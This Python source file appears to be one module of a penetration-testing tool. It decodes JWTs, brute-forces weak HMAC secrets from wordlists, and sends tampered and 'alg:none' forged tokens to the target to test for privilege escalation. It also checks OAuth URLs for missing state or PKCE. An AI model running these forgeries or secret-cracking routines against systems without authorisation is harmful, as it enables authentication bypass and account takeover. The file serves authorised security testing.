#!/usr/bin/env python3
"""
Wolf Hunter - JWT & OAuth Token Attack Module
==============================================

Finds JSON Web Tokens in use (from configured auth, authenticated sessions,
discovered secrets, or the HTTP transcript) and tests them for the classic,
high-impact token weaknesses — plus a lightweight OAuth misconfiguration check.

All analysis is NON-DESTRUCTIVE:
  * Offline (always safe, no network): decode header/payload, detect
      - alg:none (unsigned tokens),
      - weak HMAC secret (brute-forced from a small built-in wordlist → forgeable),
      - missing/expired 'exp' claim,
      - sensitive data embedded in the payload (PII / roles / passwords).
  * Active (only against the in-scope target, best-effort, guarded): verify whether
    the server actually validates the signature by sending a payload-tampered token
    (privilege escalation attempt) and an alg:none forgery, comparing against an
    invalid-token baseline. Only reported when there is a clear, unambiguous signal.

OAuth: scans already-discovered endpoints/URLs for authorization endpoints and
flags obviously risky configuration visible in the URL (implicit flow
'response_type=token', missing 'state' CSRF param, missing PKCE).

No external crypto library is required — HMAC verification uses hashlib/hmac and
base64url is handled manually, so this module works even without PyJWT installed.
"""

import re
import json
import hmac
import base64
import hashlib
from datetime import datetime, timezone
from urllib.parse import urlparse, parse_qs
from rich.console import Console
from rich.panel import Panel

console = Console()

# A JWT: three base64url segments. First two start with 'eyJ' (== '{"').
_JWT_RE = re.compile(r"eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*")

# Small built-in secret list for HMAC brute forcing (kept tiny + fast; extended
# from the target's wordlists when available).
_COMMON_SECRETS = [
    "secret", "secret123", "password", "changeme", "admin", "jwt", "jwtsecret",
    "your-256-bit-secret", "your-secret-key", "key", "private", "test", "dev",
    "supersecret", "s3cr3t", "token", "mysecret", "secretkey", "qwerty",
    "123456", "0000", "helloworld", "default", "root", "pass", "letmein",
]

# HMAC alg -> hashlib constructor
_HMAC_ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}

# Payload keys that indicate sensitive data leaking inside a (base64, not encrypted) JWT
_SENSITIVE_CLAIMS = ["password", "passwd", "pwd", "secret", "ssn", "credit",
                     "card", "email", "role", "roles", "is_admin", "isadmin",
                     "admin", "authorities", "scope", "privilege"]


class JWTTester:
    """JWT & OAuth token attack module (gated to grey-box / when tokens exist)."""

    def __init__(self, target, config, result_store, tool_executor):
        self.target = target
        self.config = config
        self.results = result_store
        self.executor = tool_executor
        self.findings = []
        self.target_info = config.get("target_info", {}) or {}
        self.url = self.target_info.get("url", target)
        self.logged_in_indicator = (config.get("auth", {}) or {}).get("logged_in_indicator")
        try:
            import requests
            self.session = requests.Session()
            self.session.verify = False
            self.session.headers.update({"User-Agent": "WolfHunter/1.0"})
            try:
                import urllib3
                urllib3.disable_warnings()
            except Exception:
                pass
        except Exception:
            self.session = None

    # ──────────────────────────────────────────────────────────────
    def run(self):
        console.print(Panel("[bold cyan]🔐 Running JWT & OAuth Token Testing[/]", border_style="cyan"))

        tokens = self._collect_tokens()
        if tokens:
            console.print(f"  [cyan]Analyzing {len(tokens)} JWT(s)...[/]")
            for tok in tokens:
                try:
                    self._analyze_token(tok)
                except Exception as e:
                    console.print(f"  [yellow]⚠ Error analyzing a token: {e}[/]")
        else:
            console.print("  [dim]No JWTs found (no bearer token, JWT cookie, or token in "
                          "discovered data). Skipping JWT tests.[/]")

        try:
            self._check_oauth()
        except Exception as e:
            console.print(f"  [yellow]⚠ OAuth check error: {e}[/]")

        self.results.add_findings(self.findings)
        console.print(f"  [green]✓ JWT/OAuth testing complete: {len(self.findings)} finding(s)[/]")
        return self.findings

    # ──────────────────────────────────────────────────────────────
    # Token discovery
    # ──────────────────────────────────────────────────────────────
    def _collect_tokens(self):
        """Gather candidate JWTs from config auth, sessions, and discovered data."""
        found = {}

        def _add(tok, src):
            tok = (tok or "").strip()
            if tok and _JWT_RE.fullmatch(tok) and tok not in found:
                found[tok] = src

        auth = self.config.get("auth", {}) or {}
        for role in auth.get("roles", []) or []:
            _add(role.get("token"), f"auth role '{role.get('name', '?')}'")

        # Authenticated sessions: Authorization header + any JWT-looking cookie.
        for name, sess in (self.config.get("auth_sessions", {}) or {}).items():
            try:
                hdr = sess.headers.get("Authorization", "")
                m = _JWT_RE.search(hdr or "")
                if m:
                    _add(m.group(0), f"session '{name}' Authorization header")
                for c in sess.cookies:
                    if _JWT_RE.fullmatch(c.value or ""):
                        _add(c.value, f"session '{name}' cookie '{c.name}'")
            except Exception:
                continue

        # Anything captured in the HTTP transcript or discovered secrets.
        try:
            for entry in (self.results.get_data("http_transcript", []) or []):
                blob = json.dumps(entry) if not isinstance(entry, str) else entry
                for m in _JWT_RE.findall(blob):
                    _add(m, "HTTP transcript")
        except Exception:
            pass

        return [(t, s) for t, s in found.items()]

    # ──────────────────────────────────────────────────────────────
    # base64url helpers
    # ──────────────────────────────────────────────────────────────
    @staticmethod
    def _b64url_decode(seg):
        seg = seg + "=" * (-len(seg) % 4)
        return base64.urlsafe_b64decode(seg.encode())

    @staticmethod
    def _b64url_encode(raw):
        return base64.urlsafe_b64encode(raw).decode().rstrip("=")

    def _decode(self, token):
        """Return (header_dict, payload_dict, signature_str) or raise."""
        h_b64, p_b64, sig = token.split(".")
        header = json.loads(self._b64url_decode(h_b64))
        payload = json.loads(self._b64url_decode(p_b64))
        return header, payload, sig

    # ──────────────────────────────────────────────────────────────
    # Per-token analysis
    # ──────────────────────────────────────────────────────────────
    def _analyze_token(self, tok):
        token, source = tok
        try:
            header, payload, sig = self._decode(token)
        except Exception:
            console.print("  [dim]A candidate token was not a decodable JWT; skipping.[/]")
            return

        alg = str(header.get("alg", "")).strip()
        console.print(f"  [cyan]JWT[/] alg=[bold]{alg or '?'}[/] from {source}")

        # 1) alg:none — unsigned tokens are trivially forgeable if accepted.
        if alg.lower() == "none":
            self._add_finding(
                "JWT Uses 'alg: none' (Unsigned Token)", "critical",
                "A JWT in use declares the 'none' algorithm, meaning it carries no signature. "
                "If the server accepts it, anyone can forge arbitrary tokens (full auth bypass).",
                evidence=f"Source: {source}\nHeader: {json.dumps(header)}",
                remediation="Reject 'none' as an algorithm server-side; pin an explicit allow-list "
                            "of signing algorithms and always verify the signature.",
                owasp="A02:2021 - Cryptographic Failures", cvss=9.1,
            )

        # 2) Weak HMAC secret — if we can brute-force it, tokens are forgeable.
        if alg.upper() in _HMAC_ALGS:
            secret = self._crack_hmac_secret(token, alg.upper())
            if secret is not None:
                self._add_finding(
                    "JWT Signed With Weak/Guessable HMAC Secret", "critical",
                    "The HMAC secret used to sign the JWT was recovered from a small wordlist. "
                    "An attacker who knows the secret can forge valid tokens for any user/role.",
                    evidence=f"Source: {source}\nAlgorithm: {alg}\nRecovered secret: '{secret}'",
                    remediation="Use a long, high-entropy random secret (>= 32 bytes) stored securely; "
                                "rotate the current secret immediately as it is compromised.",
                    owasp="A02:2021 - Cryptographic Failures", cvss=9.0,
                )

        # 3) Expiration hygiene.
        if "exp" not in payload:
            self._add_finding(
                "JWT Has No Expiration ('exp' claim missing)", "medium",
                "The JWT does not include an 'exp' claim, so a stolen token is valid forever.",
                evidence=f"Source: {source}\nClaims: {list(payload.keys())}",
                remediation="Always set a short 'exp' and validate it server-side; support revocation.",
                owasp="A07:2021 - Identification & Authentication Failures", cvss=5.3,
            )
        else:
            try:
                if int(payload["exp"]) < int(datetime.now(timezone.utc).timestamp()):
                    self._add_finding(
                        "Expired JWT Still In Use", "low",
                        "A JWT whose 'exp' is in the past was observed in use; verify the server "
                        "actually rejects expired tokens.",
                        evidence=f"Source: {source}\nexp={payload['exp']}",
                        remediation="Ensure expired tokens are rejected on every request.",
                        owasp="A07:2021 - Identification & Authentication Failures", cvss=3.1,
                    )
            except (ValueError, TypeError):
                pass

        # 4) Sensitive data in the (only base64-encoded, not encrypted) payload.
        leaked = [k for k in payload.keys() if any(s in str(k).lower() for s in _SENSITIVE_CLAIMS)]
        if leaked:
            self._add_finding(
                "Sensitive Data Exposed in JWT Payload", "low",
                "The JWT payload is only base64-encoded (not encrypted) and contains sensitive "
                f"claims readable by anyone who captures the token: {', '.join(leaked)}.",
                evidence=f"Source: {source}\nSensitive claims: {leaked}",
                remediation="Do not store secrets/PII in JWTs; keep only opaque identifiers, or use "
                            "encrypted tokens (JWE).",
                owasp="A02:2021 - Cryptographic Failures", cvss=3.5,
            )

        # 5) Active signature-verification test (best-effort, guarded).
        try:
            self._active_signature_test(token, header, payload, sig, source)
        except Exception:
            pass

    # ──────────────────────────────────────────────────────────────
    def _crack_hmac_secret(self, token, alg):
        """Try to recover the HMAC secret from the built-in + target wordlists."""
        try:
            signing_input, _, sig = token.rpartition(".")
            signing_input_bytes = signing_input.encode()
            hasher = _HMAC_ALGS[alg]
        except Exception:
            return None

        # Extend the built-in list with the target's password wordlist if present.
        candidates = list(_COMMON_SECRETS)
        try:
            wl = (self.config.get("wordlists", {}) or {}).get("passwords")
            if wl:
                import os
                if os.path.exists(wl):
                    with open(wl, "r", errors="ignore") as fh:
                        for i, line in enumerate(fh):
                            if i >= 2000:   # cap for speed/safety
                                break
                            candidates.append(line.strip())
        except Exception:
            pass

        for secret in candidates:
            if not secret:
                continue
            try:
                expected = self._b64url_encode(
                    hmac.new(secret.encode(), signing_input_bytes, hasher).digest())
                if hmac.compare_digest(expected, sig):
                    return secret
            except Exception:
                continue
        return None

    # ──────────────────────────────────────────────────────────────
    def _active_signature_test(self, token, header, payload, sig, source):
        """Check whether the server verifies the signature at all.

        Sends a payload-tampered token (privilege escalation attempt) and compares
        against a garbage-token baseline. Only reports on a clear signal to avoid
        false positives. Requires a bearer-style protected endpoint (self.url).
        """
        if self.session is None:
            return
        # Only meaningful if the token is actually used as a bearer credential.
        auth_type = (self.config.get("auth", {}) or {}).get("type", "")
        if auth_type and auth_type.lower() != "bearer":
            return

        base = self.url
        # Baseline 1: original token (expected authorized).
        orig = self._get_with_bearer(base, token)
        # Baseline 2: obviously invalid token (expected rejected).
        garbage = self._get_with_bearer(base, token[:-3] + "AAA" if len(token) > 3 else "x.y.z")
        if orig is None or garbage is None:
            return

        # If original and garbage look the same, the endpoint isn't auth-gated → inconclusive.
        if self._resp_equiv(orig, garbage):
            return

        # Tamper the payload (escalate privilege) but KEEP the original signature.
        tampered_payload = dict(payload)
        for k in ("role", "roles", "is_admin", "isadmin", "admin", "user", "sub"):
            if k in tampered_payload:
                if isinstance(tampered_payload[k], bool):
                    tampered_payload[k] = True
                else:
                    tampered_payload[k] = "admin"
        tampered_payload.setdefault("admin", True)
        tampered = ".".join([
            token.split(".")[0],
            self._b64url_encode(json.dumps(tampered_payload, separators=(",", ":")).encode()),
            sig,
        ])
        t_resp = self._get_with_bearer(base, tampered)

        # alg:none forgery (no signature at all).
        none_header = dict(header)
        none_header["alg"] = "none"
        none_tok = ".".join([
            self._b64url_encode(json.dumps(none_header, separators=(",", ":")).encode()),
            self._b64url_encode(json.dumps(tampered_payload, separators=(",", ":")).encode()),
            "",
        ])
        n_resp = self._get_with_bearer(base, none_tok)

        # A tampered/forged token that is ACCEPTED (looks like the authorized baseline,
        # and clearly different from the rejected garbage baseline) => signature not verified.
        if t_resp is not None and self._resp_equiv(t_resp, orig) and not self._resp_equiv(t_resp, garbage):
            self._add_finding(
                "JWT Signature Not Verified (Payload Tampering Accepted)", "critical",
                "The server accepted a JWT whose payload was modified (privilege escalation) while "
                "keeping the original signature — proving the signature is not validated. An attacker "
                "can rewrite any claim (e.g. role=admin) and be trusted.",
                evidence=f"Source: {source}\nTampered claims: {tampered_payload}\n"
                         f"Endpoint: {base}",
                remediation="Verify the JWT signature on every request with the correct key and a "
                            "strict algorithm allow-list; reject tokens that fail verification.",
                owasp="A02:2021 - Cryptographic Failures", endpoint=base, cvss=9.1,
            )
        elif n_resp is not None and self._resp_equiv(n_resp, orig) and not self._resp_equiv(n_resp, garbage):
            self._add_finding(
                "JWT 'alg:none' Forgery Accepted", "critical",
                "The server accepted an unsigned ('alg:none') JWT with attacker-controlled claims, "
                "allowing full authentication bypass / privilege escalation.",
                evidence=f"Source: {source}\nForged claims: {tampered_payload}\nEndpoint: {base}",
                remediation="Never accept 'none'; pin an explicit signing-algorithm allow-list and "
                            "always verify signatures.",
                owasp="A02:2021 - Cryptographic Failures", endpoint=base, cvss=9.8,
            )

    def _get_with_bearer(self, url, token):
        """GET url with a bearer token. Returns (status, normalized_body) or None."""
        try:
            r = self.session.get(url, headers={"Authorization": f"Bearer {token}"},
                                 timeout=12, allow_redirects=False)
            return (r.status_code, (r.text or "")[:4000])
        except Exception:
            return None

    def _resp_equiv(self, a, b):
        """Two responses are 'equivalent' if status matches and bodies are close in size."""
        if a is None or b is None:
            return False
        if a[0] != b[0]:
            return False
        la, lb = len(a[1]), len(b[1])
        if self.logged_in_indicator:
            return (self.logged_in_indicator.lower() in a[1].lower()) == \
                   (self.logged_in_indicator.lower() in b[1].lower())
        # Bodies within 5% length of each other.
        if max(la, lb) == 0:
            return True
        return abs(la - lb) / max(la, lb) < 0.05

    # ──────────────────────────────────────────────────────────────
    # OAuth misconfiguration (lightweight, based on discovered URLs)
    # ──────────────────────────────────────────────────────────────
    def _check_oauth(self):
        urls = set()
        endpoints = self.results.get_data("endpoints", {}) or {}
        if isinstance(endpoints, dict):
            for bucket in ("all", "api_endpoints", "login_pages"):
                for u in endpoints.get(bucket, []) or []:
                    urls.add(u)
        deep = self.results.get_data("deep_discovery", {}) or {}
        for u in (deep.get("urls", []) or []) + (deep.get("api_endpoints", []) or []):
            urls.add(u)

        for u in urls:
            low = str(u).lower()
            if not any(k in low for k in ("oauth", "authorize", "/auth?", "response_type", "connect/authorize")):
                continue
            try:
                q = parse_qs(urlparse(u).query)
            except Exception:
                q = {}
            rt = ",".join(q.get("response_type", []))
            if rt and "token" in rt:
                self._add_finding(
                    "OAuth Implicit Flow In Use (response_type=token)", "medium",
                    "An OAuth authorization URL requests the implicit flow (response_type=token), which "
                    "returns access tokens in the URL fragment and is deprecated as insecure.",
                    evidence=f"URL: {u}",
                    remediation="Use the Authorization Code flow with PKCE instead of the implicit flow.",
                    owasp="A02:2021 - Cryptographic Failures", endpoint=u, cvss=5.3,
                )
            if ("oauth" in low or "authorize" in low) and "state" not in q:
                self._add_finding(
                    "OAuth Authorization Missing 'state' (CSRF)", "medium",
                    "An OAuth authorization request omits the 'state' parameter, exposing the flow to "
                    "CSRF / authorization-code injection.",
                    evidence=f"URL: {u}",
                    remediation="Always include and validate a random, per-session 'state' parameter.",
                    owasp="A01:2021 - Broken Access Control", endpoint=u, cvss=5.4,
                )
            if ("oauth" in low or "authorize" in low) and not any(
                    k in q for k in ("code_challenge", "code_challenge_method")):
                self._add_finding(
                    "OAuth Authorization Without PKCE", "low",
                    "An OAuth authorization request does not use PKCE (code_challenge), weakening "
                    "protection against authorization-code interception on public clients.",
                    evidence=f"URL: {u}",
                    remediation="Adopt PKCE (S256) for all OAuth authorization-code flows.",
                    owasp="A02:2021 - Cryptographic Failures", endpoint=u, cvss=3.7,
                )

    # ──────────────────────────────────────────────────────────────
    def _add_finding(self, title, severity, description, evidence="", remediation="",
                     owasp="", tool="JWT/OAuth Tester", endpoint="", cvss=0.0, cve=""):
        self.findings.append({
            "title": title, "severity": severity, "description": description,
            "evidence": evidence, "remediation": remediation, "owasp_category": owasp,
            "tool_used": tool, "module": "JWTTester", "cvss_score": cvss,
            "cve_id": cve, "endpoint": endpoint or self.url,
            "timestamp": datetime.now().isoformat(),
        })
